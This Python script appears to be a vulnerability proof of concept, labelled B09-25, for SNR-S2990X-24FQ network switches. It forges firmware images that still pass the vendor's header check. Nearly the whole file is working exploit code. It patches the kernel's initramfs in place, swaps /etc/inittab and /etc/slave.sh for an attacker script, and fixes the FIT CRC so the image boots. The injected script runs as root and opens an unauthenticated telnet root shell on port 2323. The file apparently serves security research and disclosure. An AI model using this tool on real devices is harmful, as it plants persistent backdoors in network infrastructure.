#!/usr/bin/env python3
"""B09-25 PoC: forge SNR-S2990X-24FQ images from the official R1.0 release image.

forge_minimal(stock, payload)  - keep the 256-byte vendor header (magic "nos.img", length field at 0xC,
                                 project marker at 0x60), set the length field to the new size and append
                                 arbitrary attacker bytes.  Smallest image the vendor gate accepts.

forge_bootable(stock)          - same header and the exact same file size.  Inside the kernel zImage the
                                 built-in initramfs is patched in place (nothing moves):
                                     /etc/inittab  line 3  "::restart:/sbin/init" -> "::once:/etc/slave.sh"
                                     /etc/slave.sh (vendor stack script)          -> ATTACKER_SCRIPT
                                 The gzip stream is recompressed (zlib level 9) and zero-padded to its
                                 original length (the kernel decompressor stops at the end of the gzip
                                 member), so only the FIT CRC of kernel@1 has to be refreshed.
                                 busybox init then runs the attacker script once per boot, as root.

usage: forge_image.py --stock <vendor R1.0 .img> --out <forged.img> [--minimal]
"""
import argparse, hashlib, re, struct, sys, zlib

Z_OFF, GZ_OFF = 0x1D4, 0x48EC            # kernel zImage and its gzip stream, file offsets
KERN_CRC_OFF = 0x141AA48                 # FIT /images/kernel@1/hash@1/value (algo = "crc32")
ATTACKER_SCRIPT = b'''#!/bin/sh
# B09-25 PoC: attacker-controlled file inside a forged nos.img (replaces the vendor /etc/slave.sh)
echo "ATTACKER-IMAGE-RAN uid=$(id -u) host=$(uname -n)"
echo "forged by the B09-25 PoC" > /tmp/b0925_attacker_marker
telnetd -l sh -p 2323
exit 0
'''


def sha(b):
    return hashlib.sha256(b).hexdigest()


def cpio_files(x):
    """Yield (name, data_offset, size, mode) of every entry of the newc CPIO that starts at the first
    "070701" header found in x."""
    p = re.search(rb'070701[0-9a-fA-F]{104}\.\x00', x).start()
    while True:
        assert x[p:p + 6] == b'070701', 'bad cpio header at %#x' % p
        mode, size, ns = int(x[p + 14:p + 22], 16), int(x[p + 54:p + 62], 16), int(x[p + 94:p + 102], 16)
        name = x[p + 110:p + 110 + ns - 1].decode()
        dataoff = (p + 110 + ns + 3) & ~3
        if name == 'TRAILER!!!':
            return
        yield name, dataoff, size, mode
        p = (dataoff + size + 3) & ~3


def cpio_get(x, wanted):
    for name, off, size, mode in cpio_files(x):
        if name.lstrip('./') == wanted:
            return x[off:off + size]
    raise SystemExit('%s not found in the initramfs' % wanted)


def forge_minimal(stock, payload):
    hdr = bytearray(stock[:0x100])
    struct.pack_into('>I', hdr, 0xc, 0x100 + len(payload) - 0x10)   # length field = file size - 16
    return bytes(hdr) + payload


def forge_bootable(stock):
    klen = struct.unpack_from('>I', stock, Z_OFF - 8)[0]            # FIT property length of kernel@1/data
    assert klen == struct.unpack_from('<I', stock, Z_OFF + 0x2c)[0], 'unexpected zImage layout'
    d = zlib.decompressobj(31)
    x = d.decompress(stock[GZ_OFF:Z_OFF + klen])
    gz_len = Z_OFF + klen - GZ_OFF - len(d.unused_data)             # compressed bytes of the gzip stream
    inittab, slave = cpio_get(x, 'etc/inittab'), cpio_get(x, 'etc/slave.sh')
    new_inittab = inittab.replace(b'::restart:/sbin/init', b'::once:/etc/slave.sh')
    script = ATTACKER_SCRIPT + b'#' * (len(slave) - len(ATTACKER_SCRIPT) - 1) + b'\n'
    x = bytearray(x)
    for name, off, size, mode in cpio_files(x):
        if name.lstrip('./') == 'etc/inittab':
            assert len(new_inittab) == size
            x[off:off + size] = new_inittab
        elif name.lstrip('./') == 'etc/slave.sh':
            assert len(script) == size and mode & 0o111, 'slave.sh: %d bytes, mode %o' % (size, mode)
            x[off:off + size] = script
    co = zlib.compressobj(9, zlib.DEFLATED, 31)
    gz2 = co.compress(bytes(x)) + co.flush()
    assert len(gz2) <= gz_len, 'recompressed stream is %d bytes longer than the original' % (len(gz2) - gz_len)
    out = bytearray(stock)
    out[GZ_OFF:GZ_OFF + gz_len] = gz2 + b'\0' * (gz_len - len(gz2))
    struct.pack_into('>I', out, KERN_CRC_OFF, zlib.crc32(out[Z_OFF:Z_OFF + klen]))
    return bytes(out), {'image': len(stock), 'kernel_blob': klen, 'gzip_stream': gz_len, 'gzip_new': len(gz2),
                        'inittab': new_inittab.decode()}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--stock', required=True)
    ap.add_argument('--out', required=True)
    ap.add_argument('--minimal', action='store_true', help='vendor header + a text body instead of a bootable image')
    a = ap.parse_args()
    stock = open(a.stock, 'rb').read()
    assert stock[:8] == b'nos.img\x00' and stock[0x100:0x104] == bytes.fromhex('d00dfeed')
    if a.minimal:
        out = forge_minimal(stock, b'ATTACKER-CONTROLLED IMAGE BODY ' * 7000)
    else:
        out, info = forge_bootable(stock)
    assert len(out) == len(stock) or a.minimal
    open(a.out, 'wb').write(out)
    print('stock  %s  %d bytes  sha256 %s' % (a.stock.rsplit("/", 1)[1], len(stock), sha(stock)))
    print('forged %s  %d bytes  sha256 %s' % (a.out.rsplit("/", 1)[1], len(out), sha(out)))
    print('header [0:8]=%r [0xc:0x10]=%s (file size - 16 = 0x%x)  [0x60:0x6a]=%r'
          % (out[:8], out[0xc:0x10].hex(), len(out) - 16, out[0x60:0x6a]))
    changed = sum(1 for i in range(min(len(out), len(stock))) if out[i] != stock[i])
    print('bytes that differ from the stock image: %d of %d' % (changed, len(stock)))
    if not a.minimal:
        print('gzip stream %d bytes, recompressed to %d + %d zero bytes; FIT kernel@1 crc32 = %#x'
              % (info['gzip_stream'], info['gzip_new'], info['gzip_stream'] - info['gzip_new'],
                 zlib.crc32(out[Z_OFF:Z_OFF + info['kernel_blob']])))
    return 0


if __name__ == '__main__':
    sys.exit(main())
